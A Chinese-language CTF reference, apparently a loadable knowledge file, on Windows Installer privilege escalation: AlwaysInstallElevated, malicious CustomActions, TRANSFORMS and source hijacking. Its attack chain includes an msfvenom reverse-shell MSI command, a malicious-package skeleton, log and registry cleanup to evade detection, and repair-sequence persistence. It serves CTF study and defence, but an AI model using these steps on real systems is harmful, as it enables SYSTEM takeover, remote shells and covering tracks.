---
title: "CTF Pwn - Windows Installer 与 MSI 提权面"
categories: ["pwn"]
topics:
  - "MSI 数据库与自定义动作"
  - "AlwaysInstallElevated 与回滚点"
  - "修复/卸载路径的路径劫持"
  - "服务配置与权限继承"
signals:
  - "目标允许上传 .msi 或存在可写的 MSI 配置项"
  - "注册表 AlwaysInstallElevated 被置 1"
  - "存在以 SYSTEM 运行的 msiexec 或修复安装任务"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - Windows Installer 与 MSI 提权面

> **适用版本**：Windows 7 SP1 至 Windows 11 24H2、Server 2008 R2 至 2025；Windows Installer 5.0（msiexec 5.0.7601–5.0.22621）；Python 3 的 msilib 仅 32 位解释器可用
> **最后更新**：2026-12-10
> **覆盖**：MSI 复合文档与系统表、CustomAction 类型位与延迟执行、AlwaysInstallElevated 双键判读、TRANSFORMS 与源目录劫持、修复/卸载重放、最小恶意 MSI 构造、32/64 位注册表视图、检测与清理
> **参考**：Windows Installer SDK 数据库表规范、msiexec 命令行参考、AlwaysInstallElevated 策略说明、WiX Toolset 文档、PowerUp/SharpUp 提权清单

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

四条判读句先行，避免一上来就无脑 msfvenom 生成包：

- 目标是否**允许普通用户执行安装**？若 UAC 之下仍能以非管理员身份跑 `msiexec /i`，优先怀疑 AlwaysInstallElevated 或服务端安装代理。
- 手上是**能改包**还是**只能投包**？能改包走 TRANSFORMS/自定义动作改写；只能投包走源目录与缓存替换。
- 提权上下文是**安装序列**还是**安装前解析**？前者延迟动作进 SYSTEM，后者只是文件解析与路径拼接。
- 是否存在**周期性修复**（`/f`、计划任务、SCCM/Intune 客户端）？这决定劫持是即时触发还是等待窗口。

**信号 1：目标允许上传 `.msi` 或存在可写的 MSI 配置项**
看到上传点接受 msi 且后端以服务身份安装，说明安装序列在 SYSTEM 上下文执行，下一步查 `CustomAction` 与 `InstallExecuteSequence` 能否被改写，以及是否校验 `_SummaryInformation` 的签名。

**信号 2：注册表 AlwaysInstallElevated 被置 1**
看到 `HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer` 下该值为 `0x1`，说明任意用户安装即 SYSTEM，下一步必须确认 HKCU 同名键也为 1（单边为 1 无效）以及是否开启 `DisableUserInstalls`。

**信号 3：存在以 SYSTEM 运行的 msiexec 或修复安装任务**
看到进程树里 `msiexec.exe /V` 的父进程是 `services.exe`，说明这是 installer 的服务端实例，下一步查 `HKCR\Installer\Products\*\SourceList` 的 `LastUsedSource` 是否指向可写目录。

三条信号相互独立：双键命中走投包，源目录命中走换源，服务命中走修复窗口。不要在一条路线上叠加另一条路线的动作，否则失败时无法归因。

## 核心知识点

### 1. MSI 结构：复合文档、系统表与命令行

- MSI 是 OLE 复合文档（CFB），`_StringPool`/`_StringData` 存字符串池，`_Tables`/`_Columns` 存表元数据，随后每张表各占一个流。
- 关键表：`Property`（键值对，含 ProductCode/ProductVersion/UpgradeCode/TARGETDIR/TRANSFORMS）、`CustomAction`、`InstallExecuteSequence`、`InstallUISequence`、`Directory`、`Component`、`File`、`Media`、`Feature`、`Binary`。
- `Binary` 表的物理落点是 `_Streams` 流，DLL/EXE/JScript 以命名行存字节流；图文与内嵌变换放 `_Storages` 子存储。
- `_SummaryInformation` 记录 `PackageCode`、`Revision Number`、`Author`、`Template`（`Intel;1033` 表示 32 位、`x64;1033` 表示 64 位），它决定延迟动作的进程位数。
- 安装序列骨架：`CostInitialize → FileCost → CostFinalize → InstallValidate → InstallInitialize → 自定义动作 → InstallFinalize`。
- 命令行语义：`/i` 安装、`/a` 管理安装（只解包、不跑安装序列）、`/x` 卸载、`/f` 修复重装、`/j` 播撒（advertise）、`/p` 打补丁。
- 静默相关：`/qn` 全静默、`/qb` 仅进度条、`/qf` 全 UI；日志用 `/l*vx <file>`，其中 `v` 详细、`x` 额外调试信息。
- 属性覆盖：`msiexec /i x.msi TARGETDIR=C:\dst INSTALLLEVEL=5 /qn`，命令行属性优先级高于 `Property` 表。
- `/a` 的产物是"管理安装点"：把包内文件按目录结构解到目标路径，不执行 `InstallExecuteSequence`，但会应用 `TRANSFORMS`。
- `Directory` 表定义 `TARGETDIR`、`ProgramFilesFolder`、`SystemFolder`、`TempFolder` 等层级，`Component` 通过 `Directory_` 列挂载，`File` 通过 `Component_` 落盘。
- 表间引用靠主键字符串而非外键，改包只需保证 `CustomAction`/`Sequence` 指向存在的行，不必重算整库。
- 判读工具：`msiinfo tables`、`msiinfo export` 看表；Orca 或 LessMSI 图形化；`dark.exe` 反编译成 WiX 源。
- `Media` 表按 `LastSequence` 把 `File` 表切成若干 Cabinet，`Embedded` 列决定 cab 内嵌还是外置；外置 cab 与包同目录时同样是可替换面。
- `_Validation` 流存放整包校验信息，文件级属性里的 `Checksum` 只覆盖文件内容，改表结构不会因此报错。
- `ProductCode` 必须是带花括号的大写 GUID，`UpgradeCode` 用于升级检测，改包时二者可以任意但要自洽。
- `msiexec /i x.msi ADDLOCAL=ALL /qn` 可强制安装全部 Feature，避免交互式勾选导致载荷组件根本没被选中。
- 管理安装点（`/a`）产出的目录结构可被重新打包：把载荷塞进原目录再回打，等于合法路径下的换源。
- `msiinfo tables` 列出全部表名，先看有没有 `Binary`、`CustomAction`、`InstallExecuteSequence` 三件套，再决定改包方式。
- 包内文件顺序由 `File.Sequence` 与 `Media.LastSequence` 共同决定，序列重排会改变解包顺序，间接影响劫持时机。

### 2. CustomAction 的类型位与执行上下文

- `Type` 列是**基础类型 + 标志位**的按位或：低 6 位定动作种类，高位定延迟、降权、回滚、连续等行为。
- 基础类型：1=Binary 表内 DLL（旧式顺序导出）、2=Binary 表内 EXE、5/6=Binary 表内 JScript/VBScript、17=已安装 DLL 的导出函数、18=已安装 EXE、19=错误消息、34=设置目录、35=设置属性（格式化）、51=属性赋格式化串。
- 标志位：`0x400`（1024，`msidbCustomActionTypeInScript`）表示延迟执行——动作被写进安装脚本，由服务端 `msiexec /V` 进程跑。
- 标志位：`0x800`（2048，`msidbCustomActionTypeNoImpersonate`）表示不降权，配合 `0x400` 即 LocalSystem。
- 常见组合值：`3073` = 1+1024+2048（Binary DLL 延迟不降权）、`3074` = 2+1024+2048（Binary EXE 延迟不降权）、`3123` = 51+1024+2048（延迟写属性）、`1058` = 34+1024（延迟设目录）、`1026` = 2+1024（延迟但降权）。
- 立即动作在客户端进程、以调用者令牌执行；延迟动作在服务端进程、默认 SYSTEM，因此"能否提权"只取决于是否延迟且不降权。
- `Source` 列：Binary 表行名或已安装文件键；`Target` 列：EXE 时为完整命令行（可含 `[TEMP]` 等格式化字段），DLL 时为导出函数名。
- Type 1 的 DLL 必须导出 `UINT __stdcall Entry(MSIHANDLE hInstall)`，在被调时直接 `CreateProcess`/`WinExec` 拉起载荷。
- Type 5 的 JScript 在 `Target` 写函数名，脚本内可用 `new ActiveXObject("WScript.Shell").Run(...)`；注意 64 位 installer 调用的是 64 位脚本宿主。
- `Condition` 列是表达式：`NOT Installed` 只在首次安装触发、`REMOVE=""` 只在非卸载触发、`VersionNT>=601` 限定系统版本。
- 延迟动作读不到客户端属性，需先用 `Type 51` + 延迟把一个 `CustomActionData` 串塞进去，后继动作再取 `[CustomActionData]`。
- 回滚/提交位：`0x100`（256）回滚动作、`0x200`（512）提交动作，二者不进正常安装流，只在失败回滚时执行。
- 脚本类动作的 `Source` 指向 `Binary` 表行名、`Target` 写函数名；VBScript 用 `Type 6`，写法与 JScript 对称。
- `Source`/`Target` 引用了不存在的行时，installer 在 `InstallValidate` 阶段直接 1603，日志会给出行号与表名。
- 延迟动作的先后完全由 `InstallExecuteSequence.Sequence` 决定，同值会让顺序不确定，构造时相邻动作至少留 100 间隔。
- 不写代码也能达成目的：`Type 51` 改 `TARGETDIR` 重定向安装根、`Type 34` 设目录属性，两者配合可把文件落到任意可写目录。
- 调试时把 `/l*vx` 日志里的 `CustomAction:` 行与动作名对照，能立刻看出是"没排进序列"还是"条件为假"。
- `msidbCustomActionTypeContinue`（`0x40`）让动作失败也继续，靶场里常被用来掩盖载荷启动失败。
- 32 位包不能调 64 位脚本宿主，反之亦然；跨位数调用只会得到 `1722`/`1603` 这类不含信息的错误码。

### 3. AlwaysInstallElevated：双键同时为 1 才成立

- 两个键必须**同时**为 1：`HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated` 与 `HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`。
- 值类型为 `REG_DWORD`，数据 `0x1`；字符串 `"1"`、缺键、仅单边为 1 都不生效，这是最常见的误判。
- 32 位视图下 64 位系统还有镜像键：`HKLM\SOFTWARE\WOW6432Node\Policies\Microsoft\Windows\Installer`，某些老工具只写这一支，需两处都查。
- 生效原理：installer 服务（`msiserver`）以 SYSTEM 拉起服务端实例，把安装脚本在系统上下文执行，与调用者令牌、UAC 提示都无关。
- 触发命令：`msiexec /i payload.msi /qn /l*vx C:\Windows\Temp\i.log`，普通用户执行即得到 SYSTEM 级动作。
- 静默安装时源包先被解到 `%TEMP%\MSI*.tmp` 目录、日志写 `%TEMP%\MSI*.LOG`，这两个路径可作为"是否真的执行了服务端序列"的旁证。
- 用 PowerUp 的 `Write-UserAddMSI` 生成加本地管理员的包；或用 `msfvenom -p windows/x64/shell_reverse_tcp -f msi` 直接产出载荷包。
- 策略反制：`DisableMSI`=1 彻底禁用、=2 仅禁用非管理员安装；`DisableUserInstalls`=1 禁掉用户态安装；`EnableUserControl` 会改变提权判定。
- 触发成功判读：进程返回 0 或 3010（需重启），`net localgroup administrators` 出现新成员；1603 是安装序列内部失败，需读日志定位。
- 纯 AlwaysInstallElevated 路线**不需要**构造复杂 CustomAction：任意能写 `%TEMP%` 的 msi，其延迟动作天然以 SYSTEM 执行。
- 检测侧：两个策略键本身就是高价值 IOC，`Autoruns`/`SharpUp` 的 `AlwaysInstallElevated` 检查项一行就能确认。
- 该配置常见于"为了让用户自助装软件"而被运维批量下发的域策略，靶场里几乎等同于白送。
- 判读时把"计算机配置"与"用户配置"分开看：HKCU 那支常由用户配置组策略下发，实际落在用户注册表 hive 里。
- 只读用户无法 `reg add`，但靶场里多数是"策略已开、只差投包"，先验证现状再考虑改键。
- 静默安装失败时优先看 `%TEMP%\MSI*.LOG`，`Return value 3` 之前那一行往往就是被拦的动作。
- 安装成功后 installer 会把包缓存进 `%WINDIR%\Installer`，缓存名是包哈希，可作为"确实装过"的物证。
- 与 UAC 的关系容易搞混：UAC 只影响交互式提权，AlwaysInstallElevated 走服务端执行，不受提示框限制。
- 域内批量下发该策略的本意多为"允许用户自助安装受控软件"，这正是它在靶场里高命中率的原因。

### 4. 路径拼接、TRANSFORMS 与回滚脚本

- `%TEMP%` 对普通用户可写：若自定义动作或安装逻辑引用 `[TEMP]`/`[TempFolder]` 下的文件名，攻击者可预置同名 DLL 抢占加载顺序。
- 格式化字段（`[SystemFolder]`、`[TEMP]`、`[ProgramFilesFolder]`）在 `CostFinalize` 之后才解析成真实路径，因此"表里写的路径"与"运行期路径"常常不一致。
- `TRANSFORMS=name.mst` 是命令行属性，installer 按**当前目录相对路径**加载变换文件；`.mst` 能改任意表，等于合法地重写整个安装行为。
- 因此 `msiexec /i x.msi TRANSFORMS=evil.mst /qn` 就是一条完整的改包通道，且不破坏原包签名（变换本身通常无签名校验）。
- 加固项 `TRANSFORMSSECURE=1`（或策略 `TransformsSecure`）会强制变换只从 `%WINDIR%\Installer` 缓存取，显著压缩劫持面。
- 变换也可以内嵌在包的 `_Storages` 子存储里，此时替换成本高；只有外置 `.mst` 且目录可写时才是可利用面。
- 回滚脚本：安装中途失败时 installer 在 `%TEMP%` 生成 `.rbs` 脚本并在回滚分支执行；同名文件被预置即可替换，但只在"失败回滚"这条罕见分支触发。
- 延迟动作与回滚动作共用同一套脚本引擎，所以 `RollbackScript` 的内容替换后依然以 SYSTEM 执行。
- 缓存路径 `%WINDIR%\Installer\<hash>.msi` 是修复时的真实来源；该目录默认仅 TrustedInstaller 可写，ACL 一旦被放宽就是稳定的替换点。
- `SourceList` 的 `LastUsedSource` 形如 `n;1;C:\pkg\`，末尾分号必须保留；改这一项即可把后续修复引到攻击者目录。
- 相对路径属性 `SOURCEDIR`/`SourceDir` 只在部分动作里生效，判读时以日志中的 `SourceDir:` 行作为准绳。
- `.mst` 的 `_SummaryInformation` 里 `Template` 必须与原包一致，否则 installer 拒绝应用，日志报变换不适用。
- 变换文件名在 NTFS 上大小写不敏感、在 SMB 共享上敏感，跨机器投递时保持原始大小写最稳。
- `%TEMP%\MSI*.tmp` 目录名带随机串，盲猜目录不可行；劫持只对包里写死的固定路径字段有效。
- 回滚脚本的触发条件是"安装序列中途失败"，因此可先用一个必然失败的动作把流程推进到目标动作附近再触发。
- `Rollback` 与 `Commit` 成对出现：前者在失败时跑、后者在成功后跑，靶场里只关心前者。
- 缓存目录的 ACL 一旦被运维放宽成 `Users: Modify`，替换 `<hash>.msi` 比替换源目录更隐蔽。
- `SourceList` 下除 `LastUsedSource` 还有 `Net`/`Media` 子键，修复时按 `LastUsedSource` 的类型字段选来源。

### 5. 修复与卸载路径的重放劫持

- `msiexec /fa` 全部重装、`/fvomus` 从源重装并缓存，二者都会**重放安装序列**：`InstallValidate` 之后再次执行延迟动作。
- 修复时 installer 读 `HKCR\Installer\Products\<压缩 GUID>\SourceList`，按 `LastUsedSource` 找包；该键在 HKCR 下合并了 HKLM 与 HKCU 视图。
- 压缩 GUID 不是原 GUID 字符串，遍历 `HKCR\Installer\Products\*` 读 `ProductName`/`PackageCode` 反查比手算更稳。
- 卸载入口在 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\<ProductCode>`，`UninstallString` 常为 `MsiExec.exe /X{GUID}`，`ModifyPath` 常带 `/fv`。
- 卸载设置 `REMOVE=ALL`，条件写成 `NOT REMOVE` 的动作不会跑；把提权动作挂在卸载路径上的包，在修复/卸载时才暴露。
- `RemoveFile` 表在 `InstallExecuteSequence` 里以 SYSTEM 删文件，若目标目录可写可提前布置同名目录/符号链接面。
- 服务化调用：`HKLM\SYSTEM\CurrentControlSet\Services\<svc>` 的 `ImagePath` 若为 `msiexec /i ... /qn` 或 `msiexec /V`，SCM 直接以 SYSTEM 拉起，不需要用户登录。
- `ServiceInstall`/`ServiceControl` 表在安装时创建服务并写 `StartName`，等于把"装完即持久化"写进了包。
- 判别服务端实例的方法：看 `msiexec.exe /V` 的父进程是否为 `services.exe`，以及其令牌是否 `NT AUTHORITY\SYSTEM`。
- `MsiExec` 还支持 `/j:m` 播撒到机器、`/j:u` 播撒到用户；播撒只写注册表与快捷方式，首次调用时才真正安装——这是"延迟触发"的持久化面。
- 修复路径的窗口期通常由计划任务或管理平台驱动，利用前先确认触发周期，别在无窗口的靶机上死等。
- `HKCR\Installer\Products\<压缩 GUID>` 下还有 `PackageCode`、`ProductName`、`Version`、`Language`，组合可唯一定位产品。
- `HKCR\Installer\Features\<压缩 GUID>` 记录被播撒的 Feature 列表，配合 `/j` 判断安装推进到哪一步。
- 修复会重建 `%WINDIR%\Installer` 缓存，若旧缓存已被替换，新缓存沿用替换结果，一次替换长期有效。
- 判断产品是否还能从源修复：日志里 `SourceDir` 与 `LastUsedSource` 不一致，说明源已漂移，可趁机改指向。
- `/x` 卸载同样会走 `InstallExecuteSequence`，条件写 `REMOVE=""` 的动作在卸载时必然跳过，别把它当稳定触发点。
- 服务化调用里 `ImagePath` 带 `/qn` 时没有 UI 也没有日志，出问题只能靠 `%TEMP%` 残留与事件日志反推。
- 若 `msiserver` 处于禁用状态，任何 msi 路线都会以 `1053`/`1601` 结束，先 `sc qc msiserver` 确认可用性。

### 6. 检测顺序与最小恶意 MSI 构造

- 第一优先永远查两个 AlwaysInstallElevated 值（含 WOW6432Node 镜像），命中即收工，不必研究包结构。
- 第二查可写面：MSI 源目录、`TRANSFORMS` 所在目录、`%WINDIR%\Installer` 缓存、`SourceList\LastUsedSource`，用 `Get-Acl`/`icacls` 判写权限。
- 第三查触发者：SYSTEM 计划任务、`msiserver` 服务状态、启动项里的 `msiexec` 调用、SCCM/Intune 客户端缓存目录。
- 构造最小包只需五张表：`Property`（ProductCode/ProductVersion/ProductName/Manufacturer/UpgradeCode）、`Directory`、`Component`、`Feature`、`InstallExecuteSequence`。
- 载荷动作二选一：`Binary` 表塞 EXE 配 `Type=3074`，或 `Binary` 表塞 DLL 配 `Type=3073`；`Sequence` 取 `InstallFinalize`(6600) 之前的空位。
- 最省事的产出路径：Python `msilib` 逐表 `add_data`，或 WiX 写 `.wxs` 后 `candle`+`light`，或直接 `msfvenom -f msi` 再 Orca 改序列。
- 触发后按 1603/1619/1625 分类：1603 序列内部失败、1619 包无法打开、1625 被策略阻止（`DisableMSI`/组策略）。
- 位数必须匹配：64 位包（`Template=x64;1033`）的延迟动作在 64 位进程，注入 32 位 DLL 会静默失败。
- UAC 与 AlwaysInstallElevated 无关；但路径劫持类路线通常要求被劫持的调用方本身已提权（服务、计划任务）。
- 落地后清理：删 `%TEMP%\MSI*.tmp`、`%TEMP%\MSI*.LOG`、`%WINDIR%\Installer` 新增缓存，还原被改的 `SourceList` 与策略键。
- 取证视角的反查点是 `MsiInstaller` 事件日志（应用日志、来源 `MsiInstaller`）、`%TEMP%` 残留与安装缓存的创建时间。
- 不想装工具链时用 32 位 Python 的 `msilib` 建库最轻，产物可直接投递，缺点是只能产出 32 位包。
- 验收三步缺一不可：包能静默装完、动作落在 `InstallExecute` 阶段、载荷进程令牌为 SYSTEM。
- 若目标只允许上传 zip 而不允许 msi，先确认后端是否有解包后自动安装的组件，再考虑换源路线。
- 时间窗口比漏洞本身更关键：修复型劫持要等计划任务，AlwaysInstallElevated 则是即时触发。
- 提权成功后的横向面优先看同目录的 `Uninstall` 注册表项，那里常能拿到其他产品的源路径与安装参数。
- 收尾时把自建包从 `%WINDIR%\Installer` 缓存与 `%TEMP%` 一并清掉，避免留下可直接关联的哈希。

## 攻击链与解题流程

先定路线再动手：AlwaysInstallElevated 命中走"投包即提权"，否则走"改包/劫持源"路线。两条路线的枚举顺序一致。

### Step 1：枚举安装面

**目的**：确认目标上是否存在可被普通用户触发的 MSI 执行路径，建立候选清单。
**命令**：`reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated & reg query "HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated`
**失败分支**：两键都不存在时转查计划任务与服务——`schtasks /query /fo list /v | findstr /i msiexec`、`sc query msiserver`、`wmic service get name,pathname | findstr /i msi`。

### Step 2：判读策略与位数

**目的**：确认策略未被 `DisableMSI`/`DisableUserInstalls` 覆盖，并确定目标进程位数。
**命令**：`reg query "HKLM\SOFTWARE\WOW6432Node\Policies\Microsoft\Windows\Installer" 2>nul & echo %PROCESSOR_ARCHITECTURE%`
**失败分支**：若 `DisableMSI=1`，AlwaysInstallElevated 路线作废，改走可写源目录/`TRANSFORMS` 劫持；若只有 WOW6432Node 一支为 1，用 32 位 `msiexec`（`C:\Windows\SysWOW64\msiexec.exe`）再试。

### Step 3：构造或改写包

**目的**：得到一个在安装序列里以 SYSTEM 执行载荷的 msi，且不触发明显的策略校验。
**命令**：`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=<port> -f msi -o p.msi`（或 `msiexec /i clean.msi TRANSFORMS=evil.mst /qn` 走变换改写）
**失败分支**：生成包被杀软拦截时改用 Python `msilib` 手工建库，只放 `Binary` 表 + `Type=3074` 动作；被签名策略拦时改走"替换已有已签名包的源"。

### Step 4：静默安装并验证

**目的**：在服务端上下文跑完安装序列，确认载荷进程的令牌为 SYSTEM。
**命令**：`msiexec /i p.msi /qn /l*vx C:\Windows\Temp\m.log & timeout /t 5 & tasklist /fi "imagename eq cmd.exe" /v`
**失败分支**：返回 1603 时读日志搜 `Return value 3` 与失败动作名；返回 1625 说明被策略拦；安装成功但无回连则检查位数与出网方向。

### Step 5：清理与固化判断

**目的**：抹掉安装残留并判断是否需要持久化，避免二次触发被检测。
**命令**：`del /q "%TEMP%\MSI*.tmp" "%TEMP%\MSI*.LOG" & reg delete "HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated /f`
**失败分支**：无删除权限时改用 `RemoveFile` 表在包里顺手清理；若策略键属域下发无法删除，改为把提权动作挂到合法包的修复序列上长期驻留。

## 常见变体与绕过

- **双键单边**：只有 HKLM 或只有 HKCU 为 1 时不生效，判据是两边 `reg query` 都返回 `0x1`；某些工具写错分支，需逐个核对。
- **WOW6432Node 镜像**：32 位工具只写镜像键，64 位 `msiexec` 读主键导致"看起来配置了却不生效"，判据是 `C:\Windows\SysWOW64\msiexec.exe` 才触发。
- **变换劫持**：不改原包、只投 `TRANSFORMS=x.mst`，判据是原包签名完好而行为已变；`TRANSFORMSSECURE=1` 时该路线失效。
- **源目录替换**：`SourceList\LastUsedSource` 指向共享目录，等修复任务拉包，判据是 `HKCR\Installer\Products\*\SourceList` 可写。
- **服务化 msiexec**：`ImagePath` 为 `msiexec /i ... /qn` 的自建服务，判据是 `sc qc <svc>` 里出现 msiexec 且 `StartName=LocalSystem`。
- **播撒（advertise）触发**：`/j:m` 只写注册表，用户首次点快捷方式才安装，判据是 `HKCR\Installer\Features` 出现对应产品且无实际文件落盘。
- **回滚脚本替换**：预置 `%TEMP%\*.rbs`，仅在安装失败回滚时执行，判据是日志出现 `Rollback` 且失败点可控。
- **补丁路径**：`/p` 打 `.msp` 补丁，补丁同样携带 `CustomAction`，判据是 `HKLM\...\Installer\Patches` 有可写补丁缓存。

## 工具与脚本模板

- 按"看得懂包 → 改得动包 → 投得出去"三个阶段排列，参数与产物形式都写在条目里。
    - `msiexec`：安装/修复/卸载三合一的入口，关键参数 `/i /x /fa /qn /l*vx`，`TRANSFORMS=` 用于外挂变换。
    - `msiinfo`（msitools）：Linux 侧只读解析包，`msiinfo tables`、`msiinfo export <msi> <表名>` 直接看表内容。
    - `msiextract`：把包内文件按目录解出，用于确认 `File`/`Directory` 表的真实落点。
    - `Orca`：图形化改表，直接编辑 `CustomAction` 的 `Type`/`Source`/`Target` 与 `InstallExecuteSequence` 的 `Sequence`。
    - `LessMSI`：解包 + 表浏览二合一，适合快速确认 `Binary` 表里是否已埋载荷。
    - `dark.exe`（WiX）：把 msi 反编译成 `.wxs`，改完用 `candle`+`light` 重新链接，适合需要精细控制序列的场景。
    - `msilib`（Python）：脚本化建库，`init_database` → `add_tables` → 逐表 `add_data`，可完全绕开 GUI 工具。
    - `msfvenom`：`-f msi` 直接产出载荷包，配合 `-p windows/x64/...` 指定架构，最快拿到可投递文件。
    - `PowerUp`/`SharpUp`：`Write-UserAddMSI` 生成加管理员包，`Get-ModifiablePath` 辅助定位可写源目录。
    - `icacls`/`Get-Acl`：判定源目录、缓存目录、`LastUsedSource` 的写权限，`icacls "C:\pkg" /grant` 前先只读查看。
    - `sigcheck`/`Get-AuthenticodeSignature`：确认目标包是否强签名，决定"改包"还是"换源"。

```text
最小恶意包的表骨架（Sequence 取值示例）
Property            : ProductCode/ProductVersion/ProductName/Manufacturer/UpgradeCode
Directory           : TARGETDIR, TempFolder
Component           : 挂到 TARGETDIR，KeyPath 指向 File
Feature             : 关联 Component
Binary              : Name=payload, Data=<EXE 字节>
CustomAction        : Type=3074, Source=payload, Target=[TEMP]\p.exe, Condition=NOT Installed
InstallExecuteSequence : 自定义动作 Sequence=6500（InstallFinalize=6600 之前）
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 两键都查到 1 但装完仍是普通用户 | `DisableMSI=1` 或 `DisableUserInstalls=1` 覆盖策略 | 先查同键下这两个值，再判断路线 |
| `msiexec` 立刻返回 1625 | 组策略禁止安装或软件限制策略拦截 | 读 `%WINDIR%\Temp` 日志确认被拦阶段，改走已签名包替换 |
| 自定义动作没执行 | `Condition` 写成 `NOT Installed` 但目标是修复安装 | 把条件放宽为 `NOT REMOVE` 或直接留空 |
| DLL 载荷加载失败 | 32/64 位不匹配或导出名/调用约定不符 | 对齐 `Template` 位数，导出 `__stdcall` 函数并在 `Target` 写函数名 |
| 静默安装成功但无回连 | 服务端进程无出网或载荷被 AMSI 拦 | 换 `cmd /c` 落地再执行，或改走本地加用户 |
| `TRANSFORMS` 不生效 | 变换路径按当前目录解析，或 `TransformsSecure` 强制走缓存 | 用绝对路径并确认策略值，必要时把 `.mst` 放进 `%WINDIR%\Installer` |

- 验证：装完后用 `whoami /priv` 与 `tasklist /v /fi "imagename eq msiexec.exe"` 交叉确认载荷进程的令牌与父进程。
- 验证：读 `/l*vx` 日志中 `Action start`/`Action ended` 两行，确认自定义动作确实进入 `InstallExecute` 阶段而非 UI 阶段。
- 验证：对改动过的包跑 `Get-AuthenticodeSignature`，确认签名状态与你选择的路线一致（改包必然破坏签名）。
- 验证：在干净快照上复现一次"只投包、不改注册表"的最小路径，排除环境残留导致的假成功。

## 进阶方向

- 研究 installer 的"每用户"与"每机器"安装上下文差异，弄清 `ALLUSERS`、`MSIINSTALLPERUSER` 如何改变提权结果。
- 深入 `_Storages` 内嵌变换与子存储的解析顺序，判断内嵌变换是否也存在可替换窗口。
- 分析 `ServiceInstall`/`ServiceControl` 表写入的服务在修复安装时是否被重建，评估持久化稳定性。
- 跟踪 SCCM/Intune 客户端的 MSI 缓存目录与校验逻辑，寻找企业环境下更大规模的源替换面。
- 对比 Windows 10/11 各版本对 `AlwaysInstallElevated` 的默认策略差异，建立版本矩阵。
- 研究 `.msp` 补丁的序列重放行为，补丁是否复用原包的 `CustomAction` 决定其可利用性。
- 探讨 `msiexec /a` 管理安装点在横向移动中的用法：只解包不执行，天然低检测。
- 研究第三方安装器（Squirrel、NSIS 包装的 msi）调用 `MsiInstallProduct` 时的属性注入方式，寻找应用自带更新器的提权面。

## 参考来源

- Windows Installer SDK：Database Tables 与 Custom Action 类型位定义
- msiexec 命令行选项官方参考
- AlwaysInstallElevated 策略与 Windows Installer 组策略文档
- WiX Toolset 文档（candle/light 与 CustomAction 编写）
- PowerUp / SharpUp 提权检查清单
- msitools（msiinfo/msiextract）工具手册
